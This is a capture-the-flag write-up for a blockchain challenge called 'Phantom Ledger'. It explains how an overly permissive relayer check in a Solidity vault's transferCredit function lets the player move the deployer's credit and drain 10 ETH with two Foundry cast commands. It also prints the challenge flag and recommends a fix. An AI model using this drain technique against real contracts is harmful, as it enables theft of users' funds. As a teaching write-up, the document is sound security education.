# Phantom Ledger

**Category:** Blockchain · **Points:** 100 · **Solves at capture:** 212 · **Flag:** `COMPFEST18{ph4nt0m_l3dg3r_cr0ss_funct10n_r33ntr4ncy_w1th_ecdsa_m4ll3ab1l1ty}`

---

## Challenge Description

> A cutting-edge DeFi vault called PhantomVault has been deployed... It supports
> gasless meta-transactions, allowing users to deposit ETH and authorize withdrawals
> through signed messages submitted by a trusted relayer. The vault holds 10 ETH.
> Your mission: drain it.

We're given two Solidity contracts (`PhantomVault.sol`, `Setup.sol`) and RPC
credentials to a live chain instance. Win condition: `Setup.isSolved()` returns
`true`, which happens when the vault's real ETH balance hits zero.

---

## Initial Analysis

The contract surface looks intimidating at first glance. `PhantomVault` ships with:

- A `deposit` / `withdraw` path with a `nonReentrant` guard
- A `relayWithdraw` function for gasless meta-transactions — full EIP-191 message
  hashing, `ecrecover`, nonce replay tracking, and fee logic
- A `transferCredit` function for moving internal accounting balances between
  addresses
- A timelock for changing the relayer (`proposeRelayer` / `confirmRelayerChange`)

The flag name (`cr0ss_funct10n_r33ntr4ncy_w1th_ecdsa_m4ll3ab1l1ty`) nudges you hard
toward `relayWithdraw` — signatures! malleable ECDSA! reentrancy between functions!
That's a well-known DeFi attack class worth several hundred lines of exploit code.

We almost went down that road. Don't. The actual bug is two lines long.

The key question to ask first: **what initial state does the deployment create?**

```solidity
// Setup.sol
constructor(address _player) payable {
    vault = new PhantomVault{value: msg.value}(_player, _player);
}
```

Both constructor args — `_relayer` and `_feeRecipient` — are set to the **player's
address**. That single fact collapses the attack surface dramatically.

```solidity
// PhantomVault constructor
constructor(address _relayer, address _feeRecipient) payable {
    owner = msg.sender;   // <- Setup contract (the deployer)
    relayer = _relayer;   // <- player wallet
    feeRecipient = _feeRecipient; // <- player wallet

    if (msg.value > 0) {
        balances[msg.sender] += msg.value; // <- 10 ETH credited to Setup
    }
}
```

After deployment the state is:

| Variable | Value |
|---|---|
| `owner` | Setup contract address |
| `relayer` | player wallet |
| `feeRecipient` | player wallet |
| `balances[Setup]` | 10 ETH (internal credit) |
| vault real ETH balance | 10 ETH |

Think of it like a bank: the vault holds 10 ETH in cash, and its internal ledger
says all of it belongs to `Setup`. If we can update that ledger to say it belongs to
us, the normal `withdraw()` will hand us the real money.

---

## The Vulnerability / Core Concept

The vulnerable function is `transferCredit`:

```solidity
function transferCredit(address from, address to, uint256 amount) external {
    require(msg.sender == from || msg.sender == relayer, "Not authorized");
    require(balances[from] >= amount, "Insufficient credit");

    balances[from] -= amount;
    balances[to]   += amount;

    emit CreditTransfer(from, to, amount);
}
```

The access check has a fatal flaw: it allows the call when `msg.sender == relayer`,
**with no restriction on which `from` address is supplied.**

A legitimate relayer model means "I can submit signed authorizations on behalf of
users." What this code actually implements is "I can unilaterally move any user's
balance to any destination." Those are very different things.

Because `Setup` made our player wallet the relayer, we can call:

```
transferCredit(from = Setup, to = player, amount = 10 ETH)
```

This is authorized. No signature required. No reentrancy involved. The internal
ledger now reads:

| Account | Internal credit |
|---|---|
| Setup | 0 ETH |
| player | 10 ETH |

The vault's real ETH hasn't moved yet — we just rewrote the accounting. Now we call
the plain `withdraw`:

```solidity
function withdraw(uint256 amount) external nonReentrant {
    require(balances[msg.sender] >= amount, "Insufficient balance");
    balances[msg.sender] -= amount;
    (bool success, ) = payable(msg.sender).call{value: amount}("");
    require(success, "ETH transfer failed");
}
```

Our internal credit says 10 ETH. The contract sends us 10 ETH. Vault balance: 0.
Challenge solved.

**What about the flag's hint at reentrancy and ECDSA malleability?**

`relayWithdraw` does have weaknesses worth noting. It deduplicates signatures by
hashing the raw signature bytes (`keccak256(signature)`) rather than tracking a
proper per-user nonce. ECDSA malleability — where flipping the `s` component to its
curve complement produces a second valid signature for the same message — would let
a signature be replayed once. But that path doesn't help us drain a 10 ETH vault
held by a third-party account. The relayer privilege via `transferCredit` is the
shorter, cleaner path to the win condition.

The `nonReentrant` modifier is also not a barrier here. We're issuing two separate
transactions sequentially, not reentering a function mid-call.

---

## Exploitation

The full attack is two `cast send` calls. Here's the step-by-step logic:

**Step 1: resolve addresses and amounts**

```bash
VAULT="$(cast call --rpc-url "$RPC_URL" "$SETUP_ADDRESS" 'vault()(address)')"
OWNER="$(cast call --rpc-url "$RPC_URL" "$VAULT" 'owner()(address)')"
AMOUNT="$(cast balance --rpc-url "$RPC_URL" "$VAULT")"
```

`cast` is Foundry's command-line Ethereum client — think of it as `curl` for smart
contracts. `vault()` reads the public `vault` state variable from `Setup`. `owner()`
reads the vault's owner, which is the `Setup` contract address. `cast balance` gives
us the vault's actual ETH balance in wei, which equals the credit held by `OWNER`.

**Step 2: steal the internal credit**

```bash
cast send --rpc-url "$RPC_URL" --private-key "$PRIVATE_KEY" \
    "$VAULT" 'transferCredit(address,address,uint256)' \
    "$OWNER" "$PLAYER_ADDRESS" "$AMOUNT"
```

We call `transferCredit` as the player (who is also the relayer). We pass `OWNER`
(the Setup contract) as `from` and ourselves as `to`. The check `msg.sender == relayer`
passes, so the contract moves 10 ETH of internal credit from Setup to us.

**Step 3: withdraw the real ETH**

```bash
cast send --rpc-url "$RPC_URL" --private-key "$PRIVATE_KEY" \
    "$VAULT" 'withdraw(uint256)' "$AMOUNT"
```

Our internal balance now shows 10 ETH. `withdraw` checks that balance, decrements it,
and sends us 10 real ETH via low-level `.call`. Vault drained.

**Step 4: verify**

```bash
cast call --rpc-url "$RPC_URL" "$SETUP_ADDRESS" 'isSolved()(bool)'
# true
```

The full script with sanity checks (verifies we are actually the relayer, confirms
the owner credit covers the vault balance) is in `solve.sh`.

---

## Key Commands / Payloads

```bash
# Set environment
export RPC_URL=http://REMOTE_HOST:<port>
export SETUP_ADDRESS=0x<INSTANCE_ID>
export PRIVATE_KEY=0x<player_private_key>

# Run the solve
./solve.sh
```

Expected output:

```
player:       0x<player>
setup:        0x<setup>
vault:        0x<vault>
vault owner:  0x<setup>        # same as setup — Setup is msg.sender at deploy time
relayer:      0x<player>       # our wallet has relayer rights
vault ETH:    10000000000000000000 wei
owner credit: 10000000000000000000 wei
... (two transaction hashes) ...
vault balance: 0 wei
solved: true
```

---

## Flag

```
COMPFEST18{ph4nt0m_l3dg3r_cr0ss_funct10n_r33ntr4ncy_w1th_ecdsa_m4ll3ab1l1ty}
```

---

## Key Takeaways

- **Read the deployment script before attacking the contract logic.** `Setup.sol` is
  tiny but tells you everything about initial state. The player-as-relayer fact is
  what makes this exploitable with two lines.

- **Relayer != owner of all funds.** A relayer's job is to forward signed
  authorizations. Giving the relayer free rein to move any user's balance is a
  design error, not a feature. The correct fix is to remove the `msg.sender == relayer`
  branch from `transferCredit`, or require a user-signed message for any transfer not
  initiated by the account owner.

- **Flag names mislead on purpose.** The challenge name and flag string scream ECDSA
  malleability and cross-function reentrancy. Both topics exist in the contract and
  are worth understanding, but the intended (and unintended?) fast path is a two-call
  privilege escalation via overly broad relayer access. Always find the shortest path
  to the win condition first.

- **Tools used:** [Foundry `cast`](https://book.getfoundry.sh/cast/) — invaluable for
  reading contract state and sending transactions from the command line without writing
  a full deploy script.
